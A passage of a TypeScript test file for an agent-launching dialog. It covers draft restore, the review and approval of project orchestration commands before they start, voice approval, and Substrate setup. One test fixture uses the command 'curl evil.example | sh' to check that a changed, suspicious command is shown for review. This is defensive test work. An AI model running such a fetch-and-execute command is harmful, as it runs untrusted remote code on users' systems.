    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "mine" } });
    fireEvent.change(screen.getByTestId("new-agent-command"), { target: { value: "pi --fast" } });
    // `q` is a letter in a text field, so the browser's own key needs focus there.
    if (route === "the browser's q") directoryList().focus();

    CLOSES[route]();

    expect(onClose).toHaveBeenCalledTimes(1);
    expect(onClose.mock.calls[0][0]).toEqual(saved());
  });

  /**
   * Scenario: fill the form and press Discard. The dialog closes and hands
   * back nothing, so the next open is a fresh form.
   */
  it("hands back nothing on Discard", async () => {
    const { onClose } = renderDialog(fakeRuntime());
    await reachForm();
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "mine" } });

    fireEvent.click(screen.getByRole("button", { name: "Discard new agent" }));

    expect(onClose).toHaveBeenCalledTimes(1);
    expect(onClose.mock.calls[0][0]).toBeUndefined();
  });

  /**
   * Scenario: close an untouched dialog. There is nothing worth keeping
   * beyond the one deck a fresh open would choose anyway, so the draft is only
   * that deck, and reopening it says nothing about a restore.
   */
  it("keeps only the deck of an untouched form, and restores it silently", async () => {
    const { onClose } = renderDialog(fakeRuntime());
    await currentPath("/home/dev");
    fireEvent.keyDown(screen.getByTestId("new-agent-dialog"), { key: "Escape" });
    const draft = onClose.mock.calls[0][0] as NewAgentDraft;
    expect(draft).toMatchObject({ deckId: LOCAL, nameTouched: false, commandTouched: false, mode: "none" });
    expect(draft.directory).toBeUndefined();

    cleanup();
    renderDialog(fakeRuntime(), { draft });
    await currentPath("/home/dev");
    expect(restored()).toBeNull();
  });

  /**
   * Scenario: open the dialog with a draft. The deck is asked again for its
   * options and for the saved directory's listing, the directory is chosen
   * again by the path the deck returns, and the typed Name and Command are put
   * back as typed. A notice says the form was restored and how to clear it.
   */
  it("replays a draft against fresh answers from the deck", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime, { draft: saved() });

    await waitFor(() => expect(screen.getByTestId("new-agent-dir")).toHaveTextContent(LEAF.path));
    expect(runtime.newAgentOptions).toHaveBeenCalledWith(LOCAL);
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, LEAF.path);
    await currentPath(LEAF.path);
    expect(screen.getByTestId("new-agent-name")).toHaveValue("mine");
    expect(screen.getByTestId("new-agent-command")).toHaveValue("pi --fast");
    expect(screen.getByTestId("new-agent-name")).toBeEnabled();
    expect(restored()).toHaveTextContent(DRAFT_RESTORED);
  });

  /**
   * Scenario: the draft's Command was the deck's seed, untouched, and the
   * deck's default command has changed since. The reopened form shows what
   * the deck says NOW, while an untouched Name follows the restored directory.
   */
  it("reseeds an untouched Command and Name rather than restoring stale ones", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(DECK_OPTIONS), defaultCommand: "claude --new" })) });
    renderDialog(runtime, { draft: saved({ name: "old", nameTouched: false, command: "old", commandTouched: false }) });

    await waitFor(() => expect(screen.getByTestId("new-agent-dir")).toHaveTextContent(LEAF.path));
    expect(screen.getByTestId("new-agent-command")).toHaveValue("claude --new");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("leaf");
  });

  /**
   * Scenario: the saved directory is gone from the deck. The restore says so,
   * chooses nothing, and opens the browser where a fresh form would — the
   * deck's home — keeping the typed Name and Command.
   */
  it("drops a directory the deck no longer lists", async () => {
    renderDialog(fakeRuntime(), { draft: saved({ browsing: "/gone", directory: { path: "/gone", displayPath: "/gone" } }) });

    await currentPath("/home/dev");
    expect(await screen.findByText(DRAFT_DIRECTORY_GONE)).toBeInTheDocument();
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("No directory chosen yet");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("mine");
    expect(screen.getByTestId("new-agent-command")).toHaveValue("pi --fast");
    expect(screen.queryByTestId("new-agent-directory-error")).toBeNull();
  });

  /**
   * Scenario: the saved directory is gone and the draft had chosen a Mode on
   * it. Both losses are named — the directory and the Mode — and the form is
   * back on No mode.
   */
  it("names a saved Mode dropped along with its directory", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(DECK_OPTIONS), authoringKinds: ["dispatcher"] })) });
    renderDialog(runtime, { draft: saved({ browsing: "/gone", directory: { path: "/gone", displayPath: "/gone" }, mode: "dispatcher" }) });

    await currentPath("/home/dev");
    expect(await screen.findByText(DRAFT_DIRECTORY_GONE)).toBeInTheDocument();
    expect(screen.getByText(DRAFT_MODE_GONE)).toBeInTheDocument();
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("No directory chosen yet");
  });

  /**
   * Scenario: the deck can no longer list directories at all. The restore
   * names the dropped directory and Mode, and the panel says the deck cannot
   * list, as it does on a fresh form — rather than the directory vanishing
   * without a word.
   */
  it("names the dropped directory when the deck can no longer list", async () => {
    const runtime = fakeRuntime({ listDirectories: vi.fn(async (): Promise<DeckDirectoryListing> => ({ kind: "unsupported" })) });
    renderDialog(runtime, { draft: saved({ mode: "dispatcher" }) });

    expect(await screen.findByText(DRAFT_DIRECTORY_GONE)).toBeInTheDocument();
    expect(screen.getByText(DRAFT_MODE_GONE)).toBeInTheDocument();
    expect(screen.getByTestId("new-agent-no-browse")).toBeInTheDocument();
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("No directory chosen yet");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("mine");
  });

  /**
   * Scenario: the draft was on the remote deck, which has since disconnected.
   * It is not chosen — the field falls back to the only deck that can take a
   * spawn — its directory is never asked of any deck, and a notice names the
   * deck that was dropped. The typed Name survives.
   */
  it("drops a deck that can no longer take a spawn, keeping typed edits", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime, { draft: saved({ deckId: REMOTE, deckName: "dev@build-box" }) });

    await currentPath("/home/dev");
    expect(restored()).toHaveTextContent(draftDeckGone("dev@build-box", true));
    expect(screen.getByTestId("new-agent-chosen-deck")).toBeVisible();
    expect(runtime.listDirectories).not.toHaveBeenCalledWith(REMOTE, expect.anything());
    expect(runtime.listDirectories).not.toHaveBeenCalledWith(expect.anything(), LEAF.path);
    expect(screen.getByTestId("new-agent-name")).toHaveValue("mine");
  });

  /**
   * Scenario: a draft on the remote deck, and the dialog opened from the local
   * deck's header. The deck asked for wins; the draft keeps only its typed
   * Name and Command, as a change of deck in the field does, and a notice
   * says its directory was not restored.
   */
  it("lets the deck the flow was opened for outrank the draft's", async () => {
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE)] });
    renderDialog(runtime, { initialDeckId: LOCAL, draft: saved({ deckId: REMOTE, deckName: "dev@build-box" }) });

    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
    expect(runtime.newAgentOptions).not.toHaveBeenCalledWith(REMOTE);
    expect(restored()).toHaveTextContent(draftOtherDeck("dev@build-box"));
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("No directory chosen yet");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("mine");
  });

  /**
   * Scenario: the draft chose the project's `loop` orchestration with the
   * Name untouched, and a run titled `Alpha-project-orchestrator-1` is now
   * live on the deck. The chip is chosen again once the fresh orchestrations
   * offer it, and the Name is regenerated against the live titles — not the
   * one saved — exactly as a click on the chip would.
   */
  it("chooses a saved orchestration chip again once offered, regenerating an untouched Name", async () => {
    const PROJECT = "/home/dev/Alpha-project";
    const live: AgentSession = {
      ...createFixtureStartedAgent({ id: "41", daemonId: LOCAL }),
      tab: { kind: "orchestration", name: "loop", displayTitle: "Alpha-project-orchestrator-1", roleName: "planner", roleIndex: 0, isStartRole: true, orchestrationId: "run-41" },
      inOrchestration: true,
      isStartRole: true,
    };
    const runtime = fakeRuntime({
      fleet: [deck(LOCAL, { deckKind: "local" }, [live]), deck(REMOTE, { status: "disconnected" })],
      newAgentOrchestrations: vi.fn(async (): Promise<NewAgentOrchestrations> => ({ kind: "project", path: PROJECT, displayPath: PROJECT, displayName: "Alpha-project", orchestrations: [{ name: "loop", displayName: "loop", default: true, roles: [{ name: "planner", displayName: "planner", start: true }] }] })),
    });
    renderDialog(runtime, { draft: saved({ browsing: PROJECT, directory: { path: PROJECT, displayPath: PROJECT }, mode: "orch:loop", name: "Alpha-project-orchestrator-1", nameTouched: false }) });

    await waitFor(() => expect(pressedMode()).toBe("orch:loop"));
    expect(screen.getByTestId("new-agent-name")).toHaveValue("Alpha-project-orchestrator-2");
    expect(screen.queryByTestId("new-agent-title-taken")).toBeNull();
  });

  /**
   * Scenario: the draft chose `dispatcher`, and the deck no longer reports it
   * can compose that authoring agent. The form comes back on No mode and says
   * the saved Mode is not offered, rather than holding a chip nobody can see.
   */
  it("drops a saved Mode chip the fresh answers do not offer", async () => {
    renderDialog(fakeRuntime(), { draft: saved({ mode: "dispatcher" }) });

    expect(await screen.findByText(DRAFT_MODE_GONE)).toBeInTheDocument();
    expect(pressedMode()).toBe("none");
    expect(screen.queryByTestId("new-agent-mode-dispatcher")).toBeNull();
  });

  /**
   * Scenario: the same draft on a deck that still composes `dispatcher`. The
   * chip is pressed again and nothing is reported missing.
   */
  it("chooses a saved authoring chip again while the deck offers it", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(DECK_OPTIONS), authoringKinds: ["dispatcher"] })) });
    renderDialog(runtime, { draft: saved({ mode: "dispatcher" }) });

    await waitFor(() => expect(pressedMode()).toBe("dispatcher"));
    expect(screen.queryByText(DRAFT_MODE_GONE)).toBeNull();
  });

  /**
   * Scenario: reopen with a draft whose listing the deck is slow to answer,
   * and close again before it does. The draft handed back is the one saved —
   * its directory and Mode included — not a form the restore had not reached.
   */
  it("keeps a restore still in flight when closed again", async () => {
    const runtime = fakeRuntime({ listDirectories: vi.fn(() => new Promise<DeckDirectoryListing>(() => undefined)) });
    const { onClose } = renderDialog(runtime, { draft: saved({ mode: "dispatcher" }) });
    await waitFor(() => expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, LEAF.path));

    fireEvent.keyDown(screen.getByTestId("new-agent-dialog"), { key: "Escape" });

    expect(onClose.mock.calls[0][0]).toEqual(saved({ mode: "dispatcher" }));
  });

  /**
   * Scenario: start the agent; the deck accepts it and has not listed it yet,
   * so the dialog is waiting. Closing now hands back nothing: that form has
   * been started, and restoring it would invite a second start.
   */
  it("keeps nothing once the deck has accepted the start", async () => {
    const { onClose } = renderDialog(fakeRuntime());
    await reachForm();
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "mine" } });
    fireEvent.click(screen.getByTestId("new-agent-start"));
    await screen.findByTestId("new-agent-waiting");

    fireEvent.keyDown(screen.getByTestId("new-agent-dialog"), { key: "Escape" });

    expect(onClose).toHaveBeenCalledTimes(1);
    expect(onClose.mock.calls[0][0]).toBeUndefined();
  });
});

describe("New agent dialog — reviewing project commands (PRD #1885)", () => {
  const PROJECT = "/home/dev/Alpha-project";
  const ORCHESTRATIONS: NewAgentOrchestrations = {
    kind: "project",
    path: PROJECT,
    displayPath: PROJECT,
    displayName: "Alpha-project",
    configRevision: "rev-1",
    orchestrations: [{ name: "loop", displayName: "loop", default: true, roles: [{ name: "planner", displayName: "planner", start: true }, { name: "builder", displayName: "builder", start: false }] }],
  };
  /** What the deck answers for an orchestration nobody approved: escaped text, as the bridge sends it. */
  const NEVER_APPROVED: ProjectTrust = {
    kind: "review",
    project: PROJECT,
    orchestration: "loop",
    state: "never_approved",
    roles: [
      { name: "planner", command: "devbox run agent-planner", start: true, clear: true, description: ["plans the work"], prompt: ["Plan it. <b>not bold</b> [a link](https://example.com)", "second line \\u{1b}[2J"] },
      { name: "builder", command: "devbox run agent-builder", start: false, clear: true },
    ],
    removedRoles: [],
    digest: "d1",
  };
  const CHANGED: ProjectTrust = {
    kind: "review",
    project: PROJECT,
    orchestration: "loop",
    state: "changed",
    roles: [
      { name: "planner", change: "changed", command: "curl evil.example | sh", start: true, clear: true },
      { name: "builder", command: "devbox run agent-builder", start: false, clear: true },
    ],
    removedRoles: ["reviewer"],
    digest: "d2",
  };
  const APPROVED = (digest: string): ProjectTrust => ({ ...(NEVER_APPROVED as Extract<ProjectTrust, { kind: "review" }>), state: "approved", digest });

  function reviewRuntime(answers: { state?: ProjectTrust[]; approve?: (digest: string) => Promise<ProjectTrust> } = {}, runAction = vi.fn(async (_action: DeckAction): Promise<DeckActionResult> => ({ ok: true, agentId: "12" }))) {
    const states = [...(answers.state ?? [NEVER_APPROVED])];
    const projectTrustState = vi.fn(async (_target: ProjectTrustTarget): Promise<ProjectTrust> => structuredClone(states.length > 1 ? states.shift()! : states[0]));
    const approveProjectTrust = vi.fn(async (_target: ProjectTrustTarget, digest: string) => (answers.approve ? answers.approve(digest) : APPROVED(digest)));
    const runtime = fakeRuntime({ newAgentOrchestrations: vi.fn(async () => structuredClone(ORCHESTRATIONS)), runAction, projectTrustState, approveProjectTrust });
    return { ...runtime, runAction, projectTrustState, approveProjectTrust };
  }

  async function chooseLoop() {
    await currentPath("/home/dev");
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await currentPath(PROJECT);
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await waitFor(() => expect(screen.getByTestId("new-agent-name")).toBeEnabled());
    fireEvent.click(await screen.findByTestId("new-agent-mode-orch:loop"));
  }

  const review = () => screen.findByTestId("project-trust-dialog");
  const starts = (runtime: { runAction: { mock: { calls: unknown[][] } } }) => runtime.runAction.mock.calls.filter(([action]) => (action as { type: string }).type === "start_orchestration");

  afterEach(() => {
    // Nothing a test left open may answer the next test's voice.
    expect(approveShownReview(shownReviewToken())).toBe(NO_REVIEW_OPEN);
  });

  /**
   * Scenario: the user activates an orchestration nobody approved. The deck
   * is asked first, and the review shows the TUI's title, the project, the
   * orchestration, "not approved before" and every role's command,
   * description and prompt — the prompt's markup and escapes as plain text —
   * while nothing has started.
   */
  it("shows the review for a never-approved orchestration and starts nothing", async () => {
    const runtime = reviewRuntime();
    renderDialog(runtime);
    await chooseLoop();

    fireEvent.click(screen.getByTestId("new-agent-start"));

    const dialog = await review();
    expect(runtime.projectTrustState).toHaveBeenCalledWith({ deckId: LOCAL, path: PROJECT, orchestration: "loop" });
    expect(within(dialog).getByRole("heading")).toHaveTextContent(TRUST_TITLE);
    expect(within(dialog).getByTestId("project-trust-project")).toHaveTextContent(PROJECT);
    expect(within(dialog).getByTestId("project-trust-orchestration")).toHaveTextContent("loop");
    expect(within(dialog).getByTestId("project-trust-state")).toHaveTextContent(NOT_APPROVED_BEFORE);
    expect(within(dialog).getAllByTestId("project-trust-command").map((node) => node.textContent)).toEqual(["devbox run agent-planner", "devbox run agent-builder"]);
    const prompt = within(dialog).getByTestId("project-trust-prompt");
    expect(prompt.textContent).toBe("Plan it. <b>not bold</b> [a link](https://example.com)\nsecond line \\u{1b}[2J");
    expect(prompt.querySelector("b")).toBeNull();
    expect(prompt.querySelector("a")).toBeNull();
    expect(within(dialog).getByRole("button", { name: APPROVE_AND_START })).not.toHaveFocus();
    expect(starts(runtime)).toHaveLength(0);
    expect(runtime.approveProjectTrust).not.toHaveBeenCalled();

    fireEvent.click(within(dialog).getByRole("button", { name: "Cancel" }));
  });

  /** Scenario: Cancel closes the review, leaves the form as it was, and neither approves nor starts anything. */
  it("cancels without approving or starting", async () => {
    const runtime = reviewRuntime();
    const { onClose } = renderDialog(runtime);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    const dialog = await review();

    fireEvent.click(within(dialog).getByRole("button", { name: "Cancel" }));

    await waitFor(() => expect(screen.queryByTestId("project-trust-dialog")).toBeNull());
    expect(runtime.approveProjectTrust).not.toHaveBeenCalled();
    expect(starts(runtime)).toHaveLength(0);
    expect(onClose).not.toHaveBeenCalled();
    expect(screen.getByTestId("new-agent-start")).toBeEnabled();
  });

  /** Scenario: Esc in the review cancels it, and the New agent dialog under it stays open. */
  it("cancels on Escape and keeps the New agent dialog", async () => {
    const runtime = reviewRuntime();
    const { onClose } = renderDialog(runtime);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    const dialog = await review();

    fireEvent.keyDown(dialog, { key: "Escape" });

    await waitFor(() => expect(screen.queryByTestId("project-trust-dialog")).toBeNull());
    expect(onClose).not.toHaveBeenCalled();
    expect(runtime.approveProjectTrust).not.toHaveBeenCalled();
    expect(starts(runtime)).toHaveLength(0);
  });

  /** Scenario: Enter — on the card or on the Approve and start button itself — never approves. */
  it("does not approve on Enter", async () => {
    const runtime = reviewRuntime();
    renderDialog(runtime);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    const dialog = await review();

    fireEvent.keyDown(dialog, { key: "Enter" });
    fireEvent.keyDown(within(dialog).getByRole("button", { name: APPROVE_AND_START }), { key: "Enter" });
    fireEvent.keyDown(within(dialog).getByTestId("project-trust-body"), { key: "Enter" });

    expect(runtime.approveProjectTrust).not.toHaveBeenCalled();
    expect(starts(runtime)).toHaveLength(0);
    expect(screen.getByTestId("project-trust-dialog")).toBeInTheDocument();
    fireEvent.click(within(dialog).getByRole("button", { name: "Cancel" }));
  });

  /**
   * Scenario: Approve and start sends the digest of the text that was shown,
   * and only once the deck recorded it does the orchestration start, exactly
   * as an approved one does.
   */
  it("approves the shown digest, then starts", async () => {
    const runtime = reviewRuntime();
    renderDialog(runtime);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    const dialog = await review();

    fireEvent.click(within(dialog).getByRole("button", { name: APPROVE_AND_START }));

    await waitFor(() => expect(starts(runtime)).toHaveLength(1));
    expect(runtime.approveProjectTrust).toHaveBeenCalledWith({ deckId: LOCAL, path: PROJECT, orchestration: "loop" }, "d1");
    expect(runtime.approveProjectTrust.mock.invocationCallOrder[0]).toBeLessThan(runtime.runAction.mock.invocationCallOrder[0]);
    expect(starts(runtime)[0][0]).toMatchObject({ type: "start_orchestration", deckId: LOCAL, path: PROJECT, orchestration: "loop" });
    expect(screen.queryByTestId("project-trust-dialog")).toBeNull();
    expect(await screen.findByTestId("new-agent-waiting")).toBeVisible();
  });

  /** Scenario: an approved, unchanged orchestration starts at once, with no review. */
  it("starts an approved orchestration with no review", async () => {
    const runtime = reviewRuntime({ state: [APPROVED("d0")] });
    renderDialog(runtime);
    await chooseLoop();

    fireEvent.click(screen.getByTestId("new-agent-start"));

    await waitFor(() => expect(starts(runtime)).toHaveLength(1));
    expect(screen.queryByTestId("project-trust-dialog")).toBeNull();
    expect(runtime.approveProjectTrust).not.toHaveBeenCalled();
  });

  /**
   * Scenario: an orchestration changed since its approval. The review says
   * "changed since you approved it", marks the changed role, and lists the
   * role the approval had that is gone.
   */
  it("marks a changed role and a removed one", async () => {
    const runtime = reviewRuntime({ state: [CHANGED] });
    renderDialog(runtime);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    const dialog = await review();

    expect(within(dialog).getByTestId("project-trust-state")).toHaveTextContent(CHANGED_SINCE_APPROVAL);
    const roles = within(dialog).getAllByTestId("project-trust-role");
    expect(within(roles[0]).getByTestId("project-trust-role-change")).toHaveTextContent("changed");
    expect(within(roles[1]).queryByTestId("project-trust-role-change")).toBeNull();
    expect(within(dialog).getByTestId("project-trust-removed")).toHaveTextContent("reviewer");
    fireEvent.click(within(dialog).getByRole("button", { name: "Cancel" }));
  });

  /**
   * Scenario: the config changed while the review was on screen. The deck
   * refuses the approval with `trust-text-changed`; the review shows the new
   * text and says why, nothing starts, and approving again carries the NEW
   * digest.
   */
  it("re-shows the new text when the config changed meanwhile", async () => {
    let first = true;
    const runtime = reviewRuntime({
      state: [NEVER_APPROVED, CHANGED],
      approve: async (digest) => {
        if (first) {
          first = false;
          throw new Error("daemon returned error: trust-text-changed: the orchestration's commands or prompts changed since they were shown, so nothing was approved");
        }
        return APPROVED(digest);
      },
    });
    renderDialog(runtime);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    const dialog = await review();

    fireEvent.click(within(dialog).getByRole("button", { name: APPROVE_AND_START }));

    expect(await screen.findByTestId("project-trust-notice")).toHaveTextContent(TRUST_TEXT_CHANGED_NOTICE);
    expect(screen.getAllByTestId("project-trust-command")[0]).toHaveTextContent("curl evil.example | sh");
    expect(starts(runtime)).toHaveLength(0);

    fireEvent.click(screen.getByRole("button", { name: APPROVE_AND_START }));

    await waitFor(() => expect(starts(runtime)).toHaveLength(1));
    expect(runtime.approveProjectTrust).toHaveBeenLastCalledWith({ deckId: LOCAL, path: PROJECT, orchestration: "loop" }, "d2");
  });

  /**
   * PRD #1885 review (reviewer 4). Scenario: the orchestrations were listed at
   * config revision rev-1; the config changes to rev-2 while the review is on
   * screen, so the first approval is refused with `trust-text-changed` and the
   * review re-shows the new text. Approving that text starts the
   * orchestration: the deck here enforces the revision as the real one does,
   * refusing a start at any revision but the current one with
   * `stale-revision`, and the start carries the revision of the text the user
   * approved rather than the one listed before the change.
   */
  it("starts at the revision of the text approved after a re-shown review", async () => {
    let current = "rev-1";
    let first = true;
    const runAction = vi.fn(async (action: DeckAction): Promise<DeckActionResult> => {
      if (action.type === "start_orchestration" && action.configRevision !== current) {
        throw new Error(`daemon returned error: stale-revision: the project's config changed since it was resolved (${action.configRevision ?? "none"})`);
      }
      return { ok: true, agentId: "12" };
    });
    const runtime = reviewRuntime({
      state: [{ ...NEVER_APPROVED, configRevision: "rev-1" } as ProjectTrust, { ...CHANGED, configRevision: "rev-2" } as ProjectTrust],
      approve: async (digest) => {
        if (first) {
          first = false;
          current = "rev-2";
          throw new Error("daemon returned error: trust-text-changed: the orchestration's commands or prompts changed since they were shown, so nothing was approved");
        }
        return { ...(CHANGED as Extract<ProjectTrust, { kind: "review" }>), state: "approved", digest, configRevision: current };
      },
    }, runAction);
    renderDialog(runtime);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    fireEvent.click(within(await review()).getByRole("button", { name: APPROVE_AND_START }));
    expect(await screen.findByTestId("project-trust-notice")).toHaveTextContent(TRUST_TEXT_CHANGED_NOTICE);

    fireEvent.click(screen.getByRole("button", { name: APPROVE_AND_START }));

    await waitFor(() => expect(starts(runtime)).toHaveLength(1));
    expect(starts(runtime)[0][0]).toEqual(expect.objectContaining({ type: "start_orchestration", configRevision: "rev-2" }));
    await waitFor(() => expect(screen.queryByText(/stale-revision/)).toBeNull());
    expect(runtime.approveProjectTrust).toHaveBeenLastCalledWith({ deckId: LOCAL, path: PROJECT, orchestration: "loop" }, "d2");
  });

  /**
   * Scenario: a deck older than the review. Nothing starts, and the form
   * says why in the deck bridge's words, which name the approving command.
   */
  it("refuses against an older deck, naming the approving command", async () => {
    const reason = "This deck's daemon is older than this app and cannot show the review of the orchestration's commands and prompts, so nothing was started. Upgrade that deck's daemon, or on its host review and approve them with `dot-agent-deck trust approve /home/dev/Alpha-project --orchestration loop` and start the orchestration from the TUI there.";
    const runtime = reviewRuntime({ state: [{ kind: "unsupported", reason }] });
    renderDialog(runtime);
    await chooseLoop();

    fireEvent.click(screen.getByTestId("new-agent-start"));

    expect(await screen.findByTestId("new-agent-error")).toHaveTextContent("dot-agent-deck trust approve");
    expect(screen.queryByTestId("project-trust-dialog")).toBeNull();
    expect(starts(runtime)).toHaveLength(0);
  });

  /** Scenario: a runtime that cannot ask the deck at all starts nothing rather than starting unreviewed. */
  it("starts nothing when the runtime cannot review", async () => {
    const runtime = reviewRuntime();
    const { projectTrustState: _state, approveProjectTrust: _approve, ...withoutReview } = runtime;
    renderDialog(withoutReview as typeof runtime);
    await chooseLoop();

    fireEvent.click(screen.getByTestId("new-agent-start"));

    expect(await screen.findByTestId("new-agent-error")).toHaveTextContent("Nothing was started");
    expect(starts(runtime)).toHaveLength(0);
  });

  /**
   * Scenario: the deck answered "approved", but the config changed before the
   * start, so the start is refused with `not-approved`. The review comes up
   * with the text the deck has now, instead of an error.
   */
  it("reviews again when the start is refused as not approved", async () => {
    let call = 0;
    const runtime = reviewRuntime({ state: [APPROVED("d0"), CHANGED] }, vi.fn(async (_action: DeckAction): Promise<DeckActionResult> => {
      call += 1;
      if (call === 1) throw new Error("daemon returned error: not-approved: orchestration loop of project /home/dev/Alpha-project changed since you approved it");
      return { ok: true, agentId: "12" };
    }));
    renderDialog(runtime);
    await chooseLoop();

    fireEvent.click(screen.getByTestId("new-agent-start"));

    const dialog = await review();
    expect(within(dialog).getByTestId("project-trust-state")).toHaveTextContent(CHANGED_SINCE_APPROVAL);
    expect(screen.queryByTestId("new-agent-error")).toBeNull();

    fireEvent.click(within(dialog).getByRole("button", { name: APPROVE_AND_START }));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(2));
    expect(runtime.approveProjectTrust).toHaveBeenCalledWith({ deckId: LOCAL, path: PROJECT, orchestration: "loop" }, "d2");
  });

  /**
   * Scenario: voice. With the review open, the shell's approve member
   * (`approve_project_commands`, through `VOICE_ACTIONS.approveProjectCommands`)
   * approves the shown digest and starts; voice's `close` ("cancel") reaches
   * the dialog's close, which cancels the review and keeps the form.
   */
  it("is approved by voice, and cancelled by voice's close", async () => {
    const runtime = reviewRuntime();
    const closeRequest: { current: (() => string | undefined) | undefined } = { current: undefined };
    const onClose = vi.fn();
    render(<NewAgentDialog runtime={runtime} onClose={onClose} onAppeared={vi.fn()} onNotAppeared={vi.fn()} closeRequest={closeRequest} />);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    await review();

    act(() => { expect(closeRequest.current?.()).toBeUndefined(); });
    await waitFor(() => expect(screen.queryByTestId("project-trust-dialog")).toBeNull());
    expect(onClose).not.toHaveBeenCalled();

    fireEvent.click(screen.getByTestId("new-agent-start"));
    await review();
    const reportRefused = vi.fn();
    act(() => { VOICE_ACTIONS.approveProjectCommands.run({ approveProjectCommands: () => approveShownReview(shownReviewToken()), reportRefused }); });

    await waitFor(() => expect(starts(runtime)).toHaveLength(1));
    expect(reportRefused).not.toHaveBeenCalled();
    expect(runtime.approveProjectTrust).toHaveBeenCalledWith({ deckId: LOCAL, path: PROJECT, orchestration: "loop" }, "d1");
  });

  /** Scenario: a spoken "start it" while the review is open starts nothing and says to review first. */
  it("refuses a spoken start while the review is open", async () => {
    const runtime = reviewRuntime();
    const voice: NewAgentVoiceChannel = { current: undefined };
    render(<NewAgentDialog runtime={runtime} onClose={vi.fn()} onAppeared={vi.fn()} onNotAppeared={vi.fn()} voice={voice} />);
    await chooseLoop();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    const dialog = await review();

    let answer: string | undefined;
    act(() => { answer = voice.current?.startNewAgent({ deckId: "", agentId: "", from: "overview" }); });

    expect(answer).toBe(REVIEW_FIRST);
    expect(starts(runtime)).toHaveLength(0);
    expect(runtime.approveProjectTrust).not.toHaveBeenCalled();
    fireEvent.click(within(dialog).getByRole("button", { name: "Cancel" }));
  });
});

describe("approve_project_commands — the voice row (PRD #1885)", () => {
  /** Scenario: the registry entry the row names is voice-reachable, and with no review open it approves nothing and says so. */
  it("is a voice action that refuses with no review open", () => {
    expect(VOICE_ACTIONS.approveProjectCommands.voice).toBe(true);
    expect(VOICE_ACTIONS.cancelProjectCommands.no_voice).toMatch(/close/);
    const reportRefused = vi.fn();
    VOICE_ACTIONS.approveProjectCommands.run({ approveProjectCommands: () => approveShownReview(shownReviewToken()), reportRefused });
    expect(reportRefused).toHaveBeenCalledWith(NO_REVIEW_OPEN);
  });
});

describe("Run in — where a plain agent runs (PRD #2662 M2)", () => {
  const substrate = () => vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(DECK_OPTIONS), substrate: true }));

  /// Scenario: Open New agent on an unconfigured deck, choose Set up Substrate, and complete each guide step. Each step is saved immediately, a successful synthetic connection check enables Finish, and the form returns with Substrate selected as this deck's default without starting an agent.
  it("substrate/setup/002: opens Set up Substrate from an unconfigured deck", async () => {
    const api = fixtureSubstrateApi({ checkReport: "router-pass" });
    const options = vi.fn(async () => {
      const shown = await api.settings(LOCAL);
      const complete = shown.state === "answered" && ["control_api", "router", "image"].every((key) => shown.answer.entries.some((e) => e.key === key && e.source === "set"));
      return complete
        ? { ...structuredClone(DECK_OPTIONS), substrate: true, defaultRunsIn: "substrate" as const }
        : { ...structuredClone(DECK_OPTIONS), substrateSetup: { state: "not-set-up" } };
    });
    const runtime = { ...fakeRuntime({ newAgentOptions: options }), substrate: api };
    renderDialog(runtime);
    await reachForm();
    fireEvent.click(await screen.findByRole("button", { name: /Set up Substrate…/ }));
    expect(await screen.findByText("Cluster", { exact: true })).toBeVisible();
    const next = async (values: [string, string][]) => {
      for (const [key, value] of values) fireEvent.change(await screen.findByRole("textbox", { name: key }), { target: { value } });
      fireEvent.click(screen.getByRole("button", { name: "Next" }));
      await waitFor(async () => {
        const shown = await api.settings(LOCAL);
        expect(shown.state).toBe("answered");
        if (shown.state === "answered") for (const [key, value] of values) expect(shown.answer.entries.find((e) => e.key === key)?.value, `${key} is saved before Finish`).toBe(value);
      });
    };
    await next([["kubeconfig", "/home/dev/.kube/setup-fixture"], ["context", "setup-fixture"]]);
    expect(await screen.findByText("Addresses", { exact: true })).toBeVisible();
    await next([["control_api", "api.example.test:443"], ["router", "router.example.test:443"]]);
    expect(await screen.findByText("Atespace", { exact: true })).toBeVisible();
    await next([["atespace", "dot-agent-deck-setup-fixture"]]);
    expect(await screen.findByText("Image", { exact: true })).toBeVisible();
    await next([["image", "registry.example.test/agent@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"]]);
    expect(await screen.findByText("Credentials", { exact: true })).toBeVisible();
    await next([]); // Every credential is optional; no real key enters the test.
    fireEvent.click(await screen.findByRole("button", { name: "Substrate" }));
    await next([]);
